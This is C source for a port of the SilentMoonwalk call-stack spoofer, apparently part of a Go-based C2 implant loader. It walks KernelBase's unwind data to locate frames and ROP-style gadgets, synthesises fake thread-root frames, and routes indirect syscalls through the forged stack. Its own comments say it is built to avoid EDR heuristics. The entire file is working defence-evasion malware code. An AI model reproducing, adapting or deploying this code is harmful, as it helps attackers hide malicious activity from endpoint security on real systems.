/*
 * SilentMoonwalk call stack spoofer (desync mode) — cgo/Go-syscall variant.
 *
 * Adapted from the Crystal-Kit loader port of SilentMoonwalk.cpp:
 *   - module/export lookup by PEB and hash when SMW_USE_NDLL is defined;
 *     otherwise the cgo-compatible GetModuleHandleA/GetProcAddress path is
 *     used (the loader's DECLSPEC_IMPORT KERNEL32$... slots are only resolved
 *     by the PICO tool, not by any import library)
 *   - the discovery half of spoof_call (exception-directory walks) is cached
 *     once per process: doing it on every syscall is far too slow and the
 *     repeated directory scans are themselves an EDR heuristic
 *   - the per-call half fills the dynamic fields and runs the desync asm
 */

// clang-format off
#include "Common.h"
#include "Functions.h"
#include "Spoof.h"
#include <windows.h>

// clang-format on
extern PVOID silentmoonwalk_spoof_call(PSPOOFER config);
// clang-format on

#ifdef SMW_USE_NDLL
#include "api_hash.h"
#include "ndll.h"
#define SMW_HASH_KERNELBASE 0x3d59908au
#define SMW_HASH_BASETHREADINITTHUNK 0x1b7735b5u
#define SMW_HASH_RTLUSERTHREADSTART 0x52a2729bu
#define SMW_MODULE(name, hash) c2_win_module_find_hash(hash)
#define SMW_SYMBOL(base, name, hash)                                           \
  c2_win_module_symbol_hash((base), (hash), 0)
#else
#define SMW_MODULE(name, hash) GetModuleHandleA(name)
#define SMW_SYMBOL(base, name, hash) GetProcAddress((base), (name))
#endif

static int rand_value(unsigned long int *next) {
  *next = *next * 1103515245 + 12345;
  return ((unsigned int)(*next / 65536) % 0x7f) + 0x20;
}

void *custom_memset(void *dest, int val, size_t len) {
  for (char *dst = (char *)dest; len != 0; len--) {
    *dst++ = (char)val;
  }
  return dest;
}

PVOID GetExceptionDirectoryAddress(HMODULE hModule, DWORD *size) {
  IMAGE_DOS_HEADER *dos;
  IMAGE_NT_HEADERS *nt;
  IMAGE_DATA_DIRECTORY *dir;

  if (!hModule || !size) {
    return NULL;
  }

  dos = (IMAGE_DOS_HEADER *)hModule;
  if (dos->e_magic != IMAGE_DOS_SIGNATURE) {
    return NULL;
  }

  nt = (IMAGE_NT_HEADERS *)((UINT_PTR)hModule + dos->e_lfanew);
  if (nt->Signature != IMAGE_NT_SIGNATURE) {
    return NULL;
  }

  dir = &nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXCEPTION];
  if (dir->VirtualAddress == 0 || dir->Size == 0) {
    return NULL;
  }

  *size = dir->Size;
  return (PVOID)((UINT_PTR)hModule + dir->VirtualAddress);
}

DWORD GetStackFrameSize(HMODULE hModule, PVOID unwindInfoAddress,
                        DWORD *targetStackOffset) {
  DWORD frameSize = 0;
  DWORD nodeIndex = 0;
  BOOL fpregHit = FALSE;
  PUNWIND_INFO unwindInfo = (PUNWIND_INFO)unwindInfoAddress;
  PUNWIND_CODE unwindCode = (PUNWIND_CODE)unwindInfo->UnwindCode;

  *targetStackOffset = 0;

  while (nodeIndex < unwindInfo->CountOfCodes) {
    frameSize = 0;

    switch (unwindCode->UnwindOp) {
    case UWOP_PUSH_NONVOL:
      if (unwindCode->OpInfo == RSP && !fpregHit) {
        return 0;
      }
      *targetStackOffset += 8;
      break;

    case UWOP_ALLOC_LARGE:
      unwindCode = (PUNWIND_CODE)((PWORD)unwindCode + 1);
      nodeIndex++;
      frameSize = unwindCode->FrameOffset;

      if (unwindCode->OpInfo == 0) {
        frameSize *= 8;
      } else {
        unwindCode = (PUNWIND_CODE)((PWORD)unwindCode + 1);
        nodeIndex++;
        frameSize += unwindCode->FrameOffset << 16;
      }
      *targetStackOffset += frameSize;
      break;

    case UWOP_ALLOC_SMALL:
      *targetStackOffset += 8 * (unwindCode->OpInfo + 1);
      break;

    case UWOP_SET_FPREG:
      if ((unwindInfo->Flags & 0x01) && (unwindInfo->Flags & 0x04)) {
        return 0;
      }
      fpregHit = TRUE;
      frameSize = (DWORD)(-16 * (int)unwindInfo->FrameOffset);
      *targetStackOffset += frameSize;
      break;

    case UWOP_SAVE_NONVOL:
      if (unwindCode->OpInfo == RBP || unwindCode->OpInfo == RSP) {
        return 0;
      }
      unwindCode = (PUNWIND_CODE)((PWORD)unwindCode + 1);
      nodeIndex++;
      break;

    case UWOP_SAVE_NONVOL_BIG:
      if (unwindCode->OpInfo == RBP || unwindCode->OpInfo == RSP) {
        return 0;
      }
      unwindCode = (PUNWIND_CODE)((PWORD)unwindCode + 2);
      nodeIndex += 2;
      break;

    case UWOP_EPILOG:
    case UWOP_SAVE_XMM128:
      unwindCode = (PUNWIND_CODE)((PWORD)unwindCode + 1);
      nodeIndex++;
      break;

    case UWOP_SPARE_CODE:
    case UWOP_SAVE_XMM128BIG:
      unwindCode = (PUNWIND_CODE)((PWORD)unwindCode + 2);
      nodeIndex += 2;
      break;

    case UWOP_PUSH_MACHFRAME:
      *targetStackOffset += (unwindCode->OpInfo == 0) ? 0x40 : 0x48;
      break;
    }

    unwindCode = (PUNWIND_CODE)((PWORD)unwindCode + 1);
    nodeIndex++;
  }

  if (unwindInfo->Flags & 0x04) {
    PRUNTIME_FUNCTION chained;

    nodeIndex = unwindInfo->CountOfCodes;
    if (nodeIndex & 1) {
      nodeIndex++;
    }
    chained = (PRUNTIME_FUNCTION)(&unwindInfo->UnwindCode[nodeIndex]);
    return GetStackFrameSize(
        hModule, (PVOID)((UINT_PTR)hModule + (DWORD)chained->UnwindData),
        targetStackOffset);
  }

  return fpregHit ? 1 : 0;
}

DWORD GetStackFrameSizeIgnoringUwopSetFpreg(HMODULE moduleBase,
                                            PVOID unwindInfoAddress,
                                            DWORD *targetStackOffset) {
  DWORD frameSize = 0;
  DWORD nodeIndex = 0;
  PUNWIND_INFO unwindInfo = (PUNWIND_INFO)unwindInfoAddress;
  PUNWIND_CODE unwindCode = (PUNWIND_CODE)unwindInfo->UnwindCode;

  *targetStackOffset = 0;

  while (nodeIndex < unwindInfo->CountOfCodes) {
    frameSize = 0;

    switch (unwindCode->UnwindOp) {
    case UWOP_PUSH_NONVOL:
      if (unwindCode->OpInfo == RSP) {
        return 0;
      }
      *targetStackOffset += 8;
      break;

    case UWOP_ALLOC_LARGE:
      unwindCode = (PUNWIND_CODE)((PWORD)unwindCode + 1);
      nodeIndex++;
      frameSize = unwindCode->FrameOffset;

      if (unwindCode->OpInfo == 0) {
        frameSize *= 8;
      } else {
        unwindCode = (PUNWIND_CODE)((PWORD)unwindCode + 1);
        nodeIndex++;
        frameSize += unwindCode->FrameOffset << 16;
      }
      *targetStackOffset += frameSize;
      break;

    case UWOP_ALLOC_SMALL:
      *targetStackOffset += 8 * (unwindCode->OpInfo + 1);
      break;

    case UWOP_SET_FPREG:
      /* ignored */
      break;

    case UWOP_SAVE_NONVOL:
      if (unwindCode->OpInfo == RSP) {
        return 0;
      }
      unwindCode = (PUNWIND_CODE)((PWORD)unwindCode + 1);
      nodeIndex++;
      break;

    case UWOP_SAVE_NONVOL_BIG:
      if (unwindCode->OpInfo == RSP) {
        return 0;
      }
      unwindCode = (PUNWIND_CODE)((PWORD)unwindCode + 2);
      nodeIndex += 2;
      break;

    case UWOP_EPILOG:
    case UWOP_SAVE_XMM128:
      unwindCode = (PUNWIND_CODE)((PWORD)unwindCode + 1);
      nodeIndex++;
      break;

    case UWOP_SPARE_CODE:
    case UWOP_SAVE_XMM128BIG:
      unwindCode = (PUNWIND_CODE)((PWORD)unwindCode + 2);
      nodeIndex += 2;
      break;

    case UWOP_PUSH_MACHFRAME:
      *targetStackOffset += (unwindCode->OpInfo == 0) ? 0x40 : 0x48;
      break;
    }

    unwindCode = (PUNWIND_CODE)((PWORD)unwindCode + 1);
    nodeIndex++;
  }

  if (unwindInfo->Flags & 0x04) {
    PRUNTIME_FUNCTION chained;

    nodeIndex = unwindInfo->CountOfCodes;
    if (nodeIndex & 1) {
      nodeIndex++;
    }
    chained = (PRUNTIME_FUNCTION)(&unwindInfo->UnwindCode[nodeIndex]);
    return GetStackFrameSizeIgnoringUwopSetFpreg(
        moduleBase, (PVOID)((UINT_PTR)moduleBase + (DWORD)chained->UnwindData),
        targetStackOffset);
  }

  return *targetStackOffset;
}

DWORD FindFrameSizeByAddress(HMODULE moduleBase, PRUNTIME_FUNCTION rt,
                             DWORD rtLastIndex, PVOID targetAddress) {
  UINT64 targetRva = (UINT64)targetAddress - (UINT64)moduleBase;
  DWORD i;

  for (i = 0; i < rtLastIndex; i++) {
    if (targetRva >= rt[i].BeginAddress && targetRva < rt[i].EndAddress) {
      PUNWIND_INFO unwindInfo =
          (PUNWIND_INFO)((UINT64)moduleBase + (DWORD)rt[i].UnwindData);
      DWORD stackSize = 0;
      return GetStackFrameSizeIgnoringUwopSetFpreg(
          moduleBase, (PVOID)unwindInfo, &stackSize);
    }
  }

  return 0;
}

DWORD GetStackFrameSizeWhereRbpIsPushedOnStack(HMODULE moduleBase,
                                               PVOID unwindInfoAddress,
                                               DWORD *targetStackOffset) {
  DWORD saveStackOffset = 0;
  DWORD backupStackOffset = 0;
  DWORD savedRegs[16];
  BOOL rbpPushed = FALSE;
  DWORD frameSize = 0;
  DWORD nodeIndex = 0;
  PUNWIND_INFO unwindInfo = (PUNWIND_INFO)unwindInfoAddress;
  PUNWIND_CODE unwindCode = (PUNWIND_CODE)unwindInfo->UnwindCode;
  DWORD countOfCodes = unwindInfo->CountOfCodes;

  *targetStackOffset = 0;
  backupStackOffset = 0;
  custom_memset(savedRegs, 0, sizeof(savedRegs));

  while (nodeIndex < countOfCodes) {
    frameSize = 0;

    switch (unwindCode->UnwindOp) {
    case UWOP_PUSH_NONVOL:
      if (unwindCode->OpInfo == RSP) {
        return 0;
      }
      if (unwindCode->OpInfo == RBP && rbpPushed) {
        return 0;
      } else if (unwindCode->OpInfo == RBP) {
        saveStackOffset = *targetStackOffset;
        rbpPushed = TRUE;
      }
      *targetStackOffset += 8;
      break;

    case UWOP_ALLOC_LARGE:
      unwindCode = (PUNWIND_CODE)((PWORD)unwindCode + 1);
      nodeIndex++;
      frameSize = unwindCode->FrameOffset;

      if (unwindCode->OpInfo == 0) {
        frameSize *= 8;
      } else {
        unwindCode = (PUNWIND_CODE)((PWORD)unwindCode + 1);
        nodeIndex++;
        frameSize += unwindCode->FrameOffset << 16;
      }
      *targetStackOffset += frameSize;
      break;

    case UWOP_ALLOC_SMALL:
      *targetStackOffset += 8 * (unwindCode->OpInfo + 1);
      break;

    case UWOP_SET_FPREG:
      return 0;

    case UWOP_SAVE_NONVOL:
      if (unwindCode->OpInfo == RSP) {
        return 0;
      } else {
        BYTE regInfo = unwindCode->OpInfo;
        savedRegs[regInfo] =
            *targetStackOffset +
            (DWORD)((PUNWIND_CODE)((PWORD)unwindCode + 1))->FrameOffset * 8;

        unwindCode = (PUNWIND_CODE)((PWORD)unwindCode + 1);
        nodeIndex++;

        if (regInfo != RBP) {
          *targetStackOffset = backupStackOffset;
          break;
        }
        if (rbpPushed) {
          return 0;
        }

        rbpPushed = TRUE;
        saveStackOffset = savedRegs[regInfo];
        *targetStackOffset = backupStackOffset;
      }
      break;

    case UWOP_SAVE_NONVOL_BIG:
      if (unwindCode->OpInfo == RSP) {
        return 0;
      } else {
        BYTE regInfo = unwindCode->OpInfo;
        savedRegs[regInfo] =
            *targetStackOffset +
            (DWORD)((PUNWIND_CODE)((PWORD)unwindCode + 1))->FrameOffset;
        savedRegs[regInfo] +=
            (DWORD)((PUNWIND_CODE)((PWORD)unwindCode + 2))->FrameOffset << 16;

        unwindCode = (PUNWIND_CODE)((PWORD)unwindCode + 2);
        nodeIndex += 2;

        if (regInfo != RBP) {
          *targetStackOffset = backupStackOffset;
          break;
        }
        if (rbpPushed) {
          return 0;
        }

        rbpPushed = TRUE;
        saveStackOffset = savedRegs[regInfo];
        *targetStackOffset = backupStackOffset;
      }
      break;

    case UWOP_EPILOG:
    case UWOP_SAVE_XMM128:
      unwindCode = (PUNWIND_CODE)((PWORD)unwindCode + 1);
      nodeIndex++;
      break;

    case UWOP_SPARE_CODE:
    case UWOP_SAVE_XMM128BIG:
      unwindCode = (PUNWIND_CODE)((PWORD)unwindCode + 2);
      nodeIndex += 2;
      break;

    case UWOP_PUSH_MACHFRAME:
      *targetStackOffset += (unwindCode->OpInfo == 0) ? 0x40 : 0x48;
      break;
    }

    unwindCode = (PUNWIND_CODE)((PWORD)unwindCode + 1);
    nodeIndex++;
  }

  if (unwindInfo->Flags & 0x04) {
    PRUNTIME_FUNCTION chained;

    nodeIndex = unwindInfo->CountOfCodes;
    if (nodeIndex & 1) {
      nodeIndex++;
    }
    chained = (PRUNTIME_FUNCTION)(&unwindInfo->UnwindCode[nodeIndex]);
    return GetStackFrameSize(
        moduleBase, (PVOID)((UINT_PTR)moduleBase + (DWORD)chained->UnwindData),
        targetStackOffset);
  }

  return saveStackOffset;
}

void FindProlog(HMODULE moduleBase, PRUNTIME_FUNCTION pRuntimeFunctionTable,
                DWORD rtLastIndex, PDWORD stackSize, PDWORD prtSaveIndex,
                PDWORD skip, PDWORD64 rtTargetOffset, PSPOOFER config) {
  DWORD suitableFrames = 0;
  DWORD i;

  *stackSize = 0;

  for (i = 0; i < rtLastIndex; i++) {
    PUNWIND_INFO unwindInfo =
        (PUNWIND_INFO)((UINT64)moduleBase +
                       (DWORD)pRuntimeFunctionTable[i].UnwindData);
    DWORD status = GetStackFrameSize(moduleBase, (PVOID)unwindInfo, stackSize);

    if (status != 0) {
      suitableFrames++;
      if (*skip >= suitableFrames) {
        continue;
      }
      *skip = suitableFrames;
      *prtSaveIndex = i;
      break;
    }
  }

  *rtTargetOffset =
      (DWORD64)((UINT64)moduleBase +
                (UINT64)pRuntimeFunctionTable[*prtSaveIndex].BeginAddress);
  config->FirstFrameFunctionPointer = (PVOID)*rtTargetOffset;
  config->FirstFrameSize = *stackSize;
}

DWORD FindPushRbp(HMODULE moduleBase, PRUNTIME_FUNCTION pRuntimeFunctionTable,
                  DWORD rtLastIndex, PDWORD stackSize, PDWORD prtSaveIndex,
                  PDWORD skip, PDWORD64 rtTargetOffset, PSPOOFER config) {
  DWORD suitableFrames = 0;
  DWORD status = 0;
  DWORD i;

  *stackSize = 0;

  for (i = 0; i < rtLastIndex; i++) {
    PUNWIND_INFO unwindInfo =
        (PUNWIND_INFO)((UINT64)moduleBase +
                       (DWORD)pRuntimeFunctionTable[i].UnwindData);
    status = GetStackFrameSizeWhereRbpIsPushedOnStack(
        moduleBase, (PVOID)unwindInfo, stackSize);

    if (status != 0) {
      suitableFrames++;
      if (*skip >= suitableFrames) {
        continue;
      }
      *skip = suitableFrames;
      *prtSaveIndex = i;
      break;
    }
  }

  *rtTargetOffset =
      (DWORD64)((UINT64)moduleBase +
                (UINT64)pRuntimeFunctionTable[*prtSaveIndex].BeginAddress);
  config->SecondFrameFunctionPointer = (PVOID)*rtTargetOffset;
  config->SecondFrameSize = *stackSize;
  config->StackOffsetWhereRbpIsPushed = status;

  return status;
}

void FindGadget(HMODULE moduleBase, PRUNTIME_FUNCTION pRuntimeFunctionTable,
                DWORD rtLastIndex, PDWORD stackSize, PDWORD prtSaveIndex,
                PDWORD skip, DWORD gadgetType, PSPOOFER config) {
  DWORD gadgets = 0;
  DWORD status = 0;
  DWORD i;
  DWORD addRspGadget = ADD_RSP_0x38;

  for (i = 0; i < rtLastIndex; i++) {
    BOOL gadgetFound = FALSE;
    UINT64 j;

    for (j = (UINT64)moduleBase + pRuntimeFunctionTable[i].BeginAddress;
         j < (UINT64)moduleBase + pRuntimeFunctionTable[i].EndAddress; j++) {
      BOOL hit = FALSE;

      if (gadgetType == 0) {
        if (*(WORD *)j == PIVOT_CALL_RBX) {
          hit = TRUE;
        }
      } else {
        if (*(DWORD *)j == addRspGadget && *(BYTE *)(j + 4) == RET) {
          hit = TRUE;
        }
      }

      if (!hit) {
        continue;
      }

      *stackSize = 0;
      {
        PUNWIND_INFO unwindInfo =
            (PUNWIND_INFO)((UINT64)moduleBase +
                           (DWORD)pRuntimeFunctionTable[i].UnwindData);
        status = GetStackFrameSizeIgnoringUwopSetFpreg(
            moduleBase, (PVOID)unwindInfo, stackSize);
      }

      if (status != 0) {
        gadgets++;
        if (*skip >= gadgets) {
          continue;
        }
        *skip = gadgets;

        if (gadgetType == 1) {
          config->AddRspXGadget = (PVOID)j;
          config->AddRspXGadgetFrameSize = *stackSize;
        } else {
          config->JmpRbxGadget = (PVOID)j;
          config->JmpRbxGadgetFrameSize = *stackSize;
        }

        gadgetFound = TRUE;
        *prtSaveIndex = i;
        break;
      }
    }

    if (gadgetFound) {
      break;
    }
  }
}

static int smw_build_template(PSPOOFER config) {
  HMODULE kernelBase;
  HMODULE kernel32;
  HMODULE ntdll;
  DWORD rtSize = 0;
  PRUNTIME_FUNCTION rt;
  DWORD rtLastIndex;
  DWORD skipProlog = 0;
  DWORD skipPushRbp = 1;
  DWORD skipJmp = 0;
  DWORD skipAddRsp = 0;
  DWORD stackSize = 0;
  DWORD rtSaveIndex = 0;
  DWORD64 rtTargetOffset = 0;

  if (!config) {
    return 0;
  }

  custom_memset(config, 0, sizeof(SPOOFER));

  kernelBase = (HMODULE)SMW_MODULE("KernelBase.dll", SMW_HASH_KERNELBASE);
  if (!kernelBase) {
    return 0;
  }
  config->KernelBaseAddress = (PVOID)kernelBase;

  /* The desync spoofer terminates the fake stack walk by pointing the
   * unwinder at kernel32!BaseThreadInitThunk + 0x14 and then at
   * ntdll!RtlUserThreadStart + 0x21. Resolve the exports and their unwind
   * frame sizes once so the assembly can synthesise the thread-root frames
   * above the patched return address. */
  kernel32 = (HMODULE)SMW_MODULE("kernel32.dll", C2_HASH_MOD_KERNEL32);
  if (kernel32) {
    config->BaseThreadInitThunkAddress = (PVOID)SMW_SYMBOL(
        kernel32, "BaseThreadInitThunk", SMW_HASH_BASETHREADINITTHUNK);
  }

  ntdll = (HMODULE)SMW_MODULE("ntdll.dll", C2_HASH_MOD_NTDLL);
  if (ntdll) {
    config->RtlUserThreadStartAddress = (PVOID)SMW_SYMBOL(
        ntdll, "RtlUserThreadStart", SMW_HASH_RTLUSERTHREADSTART);
  }

  if (kernel32 && config->BaseThreadInitThunkAddress) {
    DWORD k32RtSize = 0;
    PRUNTIME_FUNCTION k32Rt =
        (PRUNTIME_FUNCTION)GetExceptionDirectoryAddress(kernel32, &k32RtSize);
    if (k32Rt && k32RtSize >= sizeof(RUNTIME_FUNCTION)) {
      config->BaseThreadInitThunkFrameSize = FindFrameSizeByAddress(
          kernel32, k32Rt, k32RtSize / sizeof(RUNTIME_FUNCTION),
          config->BaseThreadInitThunkAddress);
    }
  }

  if (ntdll && config->RtlUserThreadStartAddress) {
    DWORD ntdllRtSize = 0;
    PRUNTIME_FUNCTION ntdllRt =
        (PRUNTIME_FUNCTION)GetExceptionDirectoryAddress(ntdll, &ntdllRtSize);
    if (ntdllRt && ntdllRtSize >= sizeof(RUNTIME_FUNCTION)) {
      config->RtlUserThreadStartFrameSize = FindFrameSizeByAddress(
          ntdll, ntdllRt, ntdllRtSize / sizeof(RUNTIME_FUNCTION),
          config->RtlUserThreadStartAddress);
    }
  }

  rt = (PRUNTIME_FUNCTION)GetExceptionDirectoryAddress(kernelBase, &rtSize);
  if (!rt || rtSize < sizeof(RUNTIME_FUNCTION)) {
    return 0;
  }
  rtLastIndex = rtSize / sizeof(RUNTIME_FUNCTION);

  {
    unsigned long int randState = SEED;
    config->FirstFrameRandomOffset = (UINT64)rand_value(&randState);
    config->SecondFrameRandomOffset = (UINT64)rand_value(&randState);
  }

  FindProlog(kernelBase, rt, rtLastIndex, &stackSize, &rtSaveIndex, &skipProlog,
             &rtTargetOffset, config);
  FindPushRbp(kernelBase, rt, rtLastIndex, &stackSize, &rtSaveIndex,
              &skipPushRbp, &rtTargetOffset, config);
  FindGadget(kernelBase, rt, rtLastIndex, &stackSize, &rtSaveIndex, &skipJmp, 0,
             config);
  FindGadget(kernelBase, rt, rtLastIndex, &stackSize, &rtSaveIndex, &skipAddRsp,
             1, config);

  if (!config->FirstFrameFunctionPointer ||
      !config->SecondFrameFunctionPointer || !config->JmpRbxGadget ||
      !config->AddRspXGadget || !config->FirstFrameSize ||
      !config->SecondFrameSize || !config->JmpRbxGadgetFrameSize ||
      !config->AddRspXGadgetFrameSize) {
    return 0;
  }

  return 1;
}

/* Process-wide cached template: the static discovery half of spoof_call. */
static SPOOFER g_smw_template;
/* 0 uninitialised, 1 building, 2 ready, 3 failed. */
static volatile LONG g_smw_state;

/* smw_ensure_init builds the template once. Concurrent callers wait for the
 * builder to publish the template before using it; a failed build is cached
 * so callers fall back to the plain indirect syscall path. */
int smw_ensure_init(void) {
  for (;;) {
    LONG state = InterlockedCompareExchange(&g_smw_state, 0, 0);
    if (state == 2) {
      return 1;
    }
    if (state == 3) {
      return 0;
    }
    if (state == 1) {
      while (InterlockedCompareExchange(&g_smw_state, 0, 0) == 1) {
      }
      continue;
    }
    if (InterlockedCompareExchange(&g_smw_state, 1, 0) == 0) {
      SPOOFER tmp;
      if (!smw_build_template(&tmp)) {
        InterlockedExchange(&g_smw_state, 3);
        return 0;
      }
      g_smw_template = tmp;
      InterlockedExchange(&g_smw_state, 2);
      return 1;
    }
  }
}

ULONG_PTR spoof_call(FUNCTION_CALL *call) {
  SPOOFER config;

  if (!call || !call->ptr || call->argc < 0 || call->argc > 8) {
    return 0;
  }
  if (!smw_ensure_init()) {
    return 0;
  }

  config = g_smw_template;

  config.SpoofFunctionPointer = call->ptr;
  config.SSN = (UINT64)call->ssn;
  config.Nargs = (UINT64)call->argc;

  config.Arg01 = (PVOID)call->args[0];
  config.Arg02 = (PVOID)call->args[1];
  config.Arg03 = (PVOID)call->args[2];
  config.Arg04 = (PVOID)call->args[3];
  config.Arg05 = (PVOID)call->args[4];
  config.Arg06 = (PVOID)call->args[5];
  config.Arg07 = (PVOID)call->args[6];
  config.Arg08 = (PVOID)call->args[7];

  return (ULONG_PTR)silentmoonwalk_spoof_call(&config);
}
